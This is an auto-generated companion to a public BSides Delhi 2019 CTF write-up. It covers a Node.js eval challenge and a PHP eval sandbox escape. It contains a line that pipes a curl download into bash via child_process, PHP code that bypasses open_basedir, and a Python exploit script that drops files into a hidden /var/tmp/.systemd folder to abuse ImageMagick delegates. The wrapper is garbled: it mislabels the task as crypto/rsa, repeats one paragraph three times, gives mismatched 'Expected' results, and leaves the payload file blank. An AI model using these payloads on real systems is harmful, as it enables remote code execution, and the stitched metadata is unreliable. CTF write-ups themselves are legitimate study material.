# BSides Delhi CTF 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-91CE3CB2D73C32F4`
> Repository: balsn/ctf_writeup
> Original path: 20190928-bsidesdelhictf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190928-bsidesdelhictf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20190928 Bsidesdelhictf
**Difficulty:** 

## Description

After a little fuzzing we found it's running nodejs eval. Half of the flag is in source code, and the other is in a another file. Flag: <REDACTED_FLAG>

## Concept

After a little fuzzing we found it's running nodejs eval. Half of the flag is in source code, and the other is in a another file. Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for BSides Delhi CTF 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Weird Calculator
- Eval Me
- Eval Me (command 2)

## Tools

curl, python, file

## Phases

### analysis: Weird Calculator

After a little fuzzing we found it's running nodejs eval. Half of the flag is in source code, and the other is in a another file. Flag: <REDACTED_FLAG>

**Expected:** require('child_process').exec('curl example.com|bash')

### analysis: Eval Me

In this callenge, we can execute php eval() but it has lots of disabled functions. openbase_dir is also set. Let's first bypass openbae_dir to see if we can directly read the flag. Sadly, no. We need to execute /readFlag. Let's collect more information: 1. putenv is not in disabed functions. 2. imagemagick plugin is installed. First, I tried to overwrite $PATH but it somehow does not work.... Anyway, at least we can bypass the php sandbox via LD_PRELOAD + imagemagick. Please see the Wallbreaker

```php
<?php
var_dump(getcwd());
mkdir('foo');
chdir('foo');
ini_set('open_basedir','..');
chdir('..');
chdir('..');
chdir('..');
chdir('..');
chdir('..');
chdir('..');
ini_set('open_basedir','/');
var_dump(file("/flag")); // because fopen, file_get_contents are disabled
var_dump(getcwd());
foreach (glob("/*flag") as $filename) {                                                                                        
    echo "$filename size " . filesize($filename) . "\n";
}
```

**Expected:** shows that we can also overwrite delegate.

### analysis: Eval Me (command 2)

In this callenge, we can execute php eval() but it has lots of disabled functions. openbase_dir is also set. Let's first bypass openbae_dir to see if we can directly read the flag. Sadly, no. We need to execute /readFlag. Let's collect more information: 1. putenv is not in disabed functions. 2. imagemagick plugin is installed. First, I tried to overwrite $PATH but it somehow does not work.... Anyway, at least we can bypass the php sandbox via LD_PRELOAD + imagemagick. Please see the Wallbreaker

```python
#!/usr/bin/env python3
import requests
s = requests.session()
payload='''
error_reporting(E_ALL);
ini_set('display_errors', 1);
mkdir('foo');
chdir('foo');
ini_set('open_basedir','..');
chdir('..');
chdir('..');
chdir('..');
chdir('..');
chdir('..');
chdir('..');
ini_set('open_basedir','/');
var_dump("------------------------------------------");
var_dump($SANDBOX);
var_dump($_FILES["file"]);
mkdir("/var/tmp/.systemd");
$fileext="pokemon";
var_dump(move_uploaded_file($_FILES["file"]["tmp_name"], "/var/tmp/.systemd/delegates.xml"));
var_dump(move_uploaded_file($_FILES["img"]["tmp_name"], "/var/tmp/.systemd/.a.".$fileext));
foreach (glob("/var/tmp/.systemd/.*") as $filename) {
    var_dump("$filename size " . filesize($filename) . "\n");
}
__halt_compiler();
array_map('rmdir', glob("/var/tmp/*"));
putenv('MAGICK_CONFIGURE_PATH=/var/tmp/.systemd');
var_dump(file("/var/tmp/.systemd/.a.".$fileext));
$img = new Imagick('/var/tmp/.systemd/.a.'.$fileext);
var_dump($img);
$img = new Imagick('/var/tmp/.systemd/.a.'.$fileext);
var_dump($img);
var_dump("------------------------------------------");
'''.replace('\n', '')
r = s.post('http://{target_ip}/', params=dict(input=payload), files={'file': ('foo', '''

  

'''), 'img': ('bar', 'bazz')})
print(r.text)
```

**Expected:** shows that we can also overwrite delegate.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190928-bsidesdelhictf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190928-bsidesdelhictf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
